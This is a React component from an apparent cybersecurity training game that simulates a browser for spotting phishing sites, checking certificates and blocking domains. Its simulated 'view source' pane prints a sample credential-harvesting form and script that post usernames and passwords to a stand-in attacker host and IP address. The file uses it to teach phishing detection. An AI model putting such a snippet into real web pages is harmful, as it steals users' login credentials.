import { useState } from 'react';
import { useGameStore } from '../../store/gameStore';
import { ToolWindow } from './ToolWindow';

const FAKE_SITES = {
  'company-login.secure-verify.ru': {
    title: 'Company Secure Login — [FAKE]',
    ssl: false,
    content: 'FAKE LOGIN PAGE — credentials are being harvested',
    suspicious: true,
  },
  'company.com': {
    title: 'Company Inc — Official Site',
    ssl: true,
    content: 'Welcome to Company Inc. Legitimate corporate website.',
    suspicious: false,
  },
  'secure-verify.ru/auth': {
    title: 'Security Verification [MALICIOUS]',
    ssl: false,
    content: 'This page is collecting your credentials!',
    suspicious: true,
  },
};

export function Browser() {
  const { currentLevel, performStep, addFeedback, completedObjectives } = useGameStore();
  const [url, setUrl] = useState('');
  const [visitedUrl, setVisitedUrl] = useState('');
  const [pageInfo, setPageInfo] = useState<typeof FAKE_SITES[keyof typeof FAKE_SITES] | null>(null);
  const [sourceVisible, setSourceVisible] = useState(false);
  const [blocked, setBlocked] = useState(false);

  if (!currentLevel) return null;

  const handleNavigate = () => {
    const trimmed = url.trim().toLowerCase().replace('https://', '').replace('http://', '');
    setVisitedUrl(trimmed);

    // Find matching fake site
    const site = Object.entries(FAKE_SITES).find(([k]) => trimmed.includes(k));
    if (site) {
      setPageInfo(site[1]);

      const obj = currentLevel.objectives.find(o => o.stepId === 'openBrowser');
      if (obj && !completedObjectives.has(obj.id)) {
        performStep('openBrowser', true, obj.id);
      }

      if (site[1].suspicious) {
        addFeedback('WARNING: This site appears suspicious! Inspect further.', 'warning');
      }
    } else {
      setPageInfo({
        title: `${trimmed} — Loading...`,
        ssl: true,
        content: 'Page content loaded.',
        suspicious: false,
      });
    }
  };

  const handleCheckSSL = () => {
    const obj = currentLevel.objectives.find(o => o.stepId === 'checkCertificate');
    if (obj && !completedObjectives.has(obj.id)) {
      if (pageInfo?.suspicious) {
        performStep('checkCertificate', true, obj.id);
        addFeedback('SSL certificate is INVALID or self-signed! This site is not secure.', 'error');
      } else {
        addFeedback('SSL certificate appears valid. Check other indicators.', 'info');
      }
    }
  };

  const handleInspectSource = () => {
    setSourceVisible(true);
    const stepIds = ['inspectSource', 'identifyInjection', 'findScripts', 'inspectPages'];
    for (const stepId of stepIds) {
      const obj = currentLevel.objectives.find(o => o.stepId === stepId);
      if (obj && !completedObjectives.has(obj.id)) {
        performStep(stepId, true, obj.id);
        addFeedback(
          pageInfo?.suspicious
            ? 'Source reveals hidden form sending credentials to attacker server!'
            : 'Source inspected. No obvious injection points found.',
          pageInfo?.suspicious ? 'error' : 'info'
        );
        break;
      }
    }
  };

  const handleBlockDomain = () => {
    setBlocked(true);
    const stepIds = ['blockDomain', 'cleanContent'];
    for (const stepId of stepIds) {
      const obj = currentLevel.objectives.find(o => o.stepId === stepId);
      if (obj && !completedObjectives.has(obj.id)) {
        performStep(stepId, true, obj.id);
        addFeedback('Malicious domain blocked at DNS level. Users protected.', 'success');
        break;
      }
    }
  };

  const handleInspectLink = () => {
    const obj = currentLevel.objectives.find(o => o.stepId === 'inspectLink');
    if (obj && !completedObjectives.has(obj.id)) {
      performStep('inspectLink', true, obj.id);
      addFeedback('Link analysis: domain "secure-verify.ru" — NOT company domain. PHISHING confirmed!', 'error');
    }
  };

  return (
    <ToolWindow
      id="browser"
      title="CYBERVERSE BROWSER — Secure Navigator"
      icon="🌐"
      defaultPosition={{ x: 140, y: 80 }}
      defaultWidth={560}
      defaultHeight={400}
    >
      <div style={{ fontFamily: 'monospace', height: '100%', display: 'flex', flexDirection: 'column' }}>
        {/* Address bar */}
        <div style={{ padding: '8px 10px', borderBottom: '1px solid rgba(0,255,65,0.2)', display: 'flex', gap: 6, alignItems: 'center', background: 'rgba(0,255,65,0.03)' }}>
          <span style={{ color: visitedUrl && pageInfo?.ssl ? '#00ff41' : '#ff6600', fontSize: 12, flexShrink: 0 }}>
            {visitedUrl && pageInfo ? (pageInfo.ssl ? '🔒' : '🔓') : '🌐'}
          </span>
          <input
            value={url}
            onChange={e => setUrl(e.target.value)}
            onKeyDown={e => e.key === 'Enter' && handleNavigate()}
            placeholder="Enter URL to analyze..."
            style={{
              background: 'transparent',
              border: 'none',
              outline: 'none',
              color: '#00ff41',
              fontSize: 12,
              fontFamily: 'monospace',
              flex: 1,
            }}
          />
          <button
            className="cyber-btn"
            style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1, flexShrink: 0 }}
            onClick={handleNavigate}
          >
            GO
          </button>
        </div>

        {/* Quick nav buttons */}
        <div style={{ padding: '6px 10px', borderBottom: '1px solid rgba(0,255,65,0.1)', display: 'flex', gap: 6, flexWrap: 'wrap' }}>
          {['company-login.secure-verify.ru', 'company.com'].map(site => (
            <button
              key={site}
              style={{
                background: 'transparent',
                border: '1px solid rgba(0,255,65,0.2)',
                color: 'rgba(0,255,65,0.5)',
                padding: '3px 8px',
                fontSize: 10,
                cursor: 'pointer',
                fontFamily: 'monospace',
              }}
              onClick={() => { setUrl(site); setVisitedUrl(''); setPageInfo(null); }}
            >
              {site.substring(0, 24)}
            </button>
          ))}
        </div>

        {/* Page content */}
        <div style={{ flex: 1, padding: 12, overflowY: 'auto' }}>
          {!visitedUrl ? (
            <div style={{ color: 'rgba(0,255,65,0.3)', fontSize: 13, textAlign: 'center', marginTop: 40 }}>
              <div style={{ fontSize: 32, marginBottom: 12 }}>🌐</div>
              Enter a URL to analyze or click a bookmark
            </div>
          ) : (
            <>
              {blocked ? (
                <div style={{ textAlign: 'center', padding: 20 }}>
                  <div style={{ color: '#ff0000', fontSize: 24, marginBottom: 12 }}>🚫</div>
                  <div style={{ color: '#ff0000', fontSize: 16, fontWeight: 700 }}>DOMAIN BLOCKED</div>
                  <div style={{ color: 'rgba(255,0,0,0.6)', fontSize: 12, marginTop: 8 }}>
                    This domain has been blocked by CyberVerse Firewall.<br />
                    Reason: Identified as malicious phishing site.
                  </div>
                </div>
              ) : (
                <>
                  <div style={{ marginBottom: 12 }}>
                    <div style={{ color: '#00ff41', fontSize: 14, fontWeight: 700, marginBottom: 4 }}>{pageInfo?.title}</div>
                    <div style={{ display: 'flex', gap: 8, marginBottom: 8 }}>
                      <span style={{
                        border: `1px solid ${pageInfo?.ssl ? 'rgba(0,255,65,0.4)' : 'rgba(255,0,0,0.4)'}`,
                        color: pageInfo?.ssl ? '#00ff41' : '#ff0000',
                        padding: '2px 8px', fontSize: 10, letterSpacing: 1,
                      }}>
                        {pageInfo?.ssl ? '🔒 SECURE' : '🔓 NOT SECURE'}
                      </span>
                      {pageInfo?.suspicious && (
                        <span style={{ border: '1px solid rgba(255,102,0,0.5)', color: '#ff6600', padding: '2px 8px', fontSize: 10, letterSpacing: 1 }}>
                          ⚠ SUSPICIOUS
                        </span>
                      )}
                    </div>
                  </div>

                  {/* Fake page body */}
                  {pageInfo?.suspicious && !sourceVisible ? (
                    <div style={{
                      border: '1px solid rgba(255,0,0,0.3)',
                      padding: 16,
                      background: 'rgba(255,0,0,0.03)',
                    }}>
                      <div style={{ color: '#ff6600', fontSize: 13, marginBottom: 12 }}>
                        {pageInfo.content}
                      </div>
                      <div style={{ color: 'rgba(0,255,65,0.5)', fontSize: 11 }}>
                        [Fake login form visible here — do not enter credentials]
                      </div>
                    </div>
                  ) : sourceVisible ? (
                    <pre style={{
                      color: '#00ff41', fontSize: 10, background: '#0a0a0a',
                      padding: 12, border: '1px solid rgba(0,255,65,0.2)',
                      overflow: 'auto', maxHeight: 160,
                    }}>
{`<form action="http://attacker.server.ru/collect" method="POST">
  <input name="username" type="text" />
  <input name="password" type="password" />
  <!-- HIDDEN: Sends to attacker -->
  <script>
    // Obfuscated credential harvester
    var x = "185.220.101.47";
    document.addEventListener('submit', e => {
      fetch('http://'+x+'/steal', {method:'POST', body: new FormData(e.target)});
    });
  </script>
</form>`}
                    </pre>
                  ) : (
                    <div style={{ color: 'rgba(0,255,65,0.7)', fontSize: 13 }}>{pageInfo?.content}</div>
                  )}
                </>
              )}
            </>
          )}
        </div>

        {/* Action buttons */}
        {visitedUrl && !blocked && (
          <div style={{ padding: '6px 10px', borderTop: '1px solid rgba(0,255,65,0.2)', display: 'flex', flexWrap: 'wrap', gap: 6 }}>
            <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleCheckSSL}>
              CHECK SSL
            </button>
            <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleInspectSource}>
              VIEW SOURCE
            </button>
            <button className="cyber-btn" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleInspectLink}>
              INSPECT LINKS
            </button>
            {pageInfo?.suspicious && (
              <button className="cyber-btn cyber-btn-red" style={{ fontSize: 10, padding: '4px 10px', letterSpacing: 1 }} onClick={handleBlockDomain}>
                BLOCK DOMAIN
              </button>
            )}
          </div>
        )}
      </div>
    </ToolWindow>
  );
}
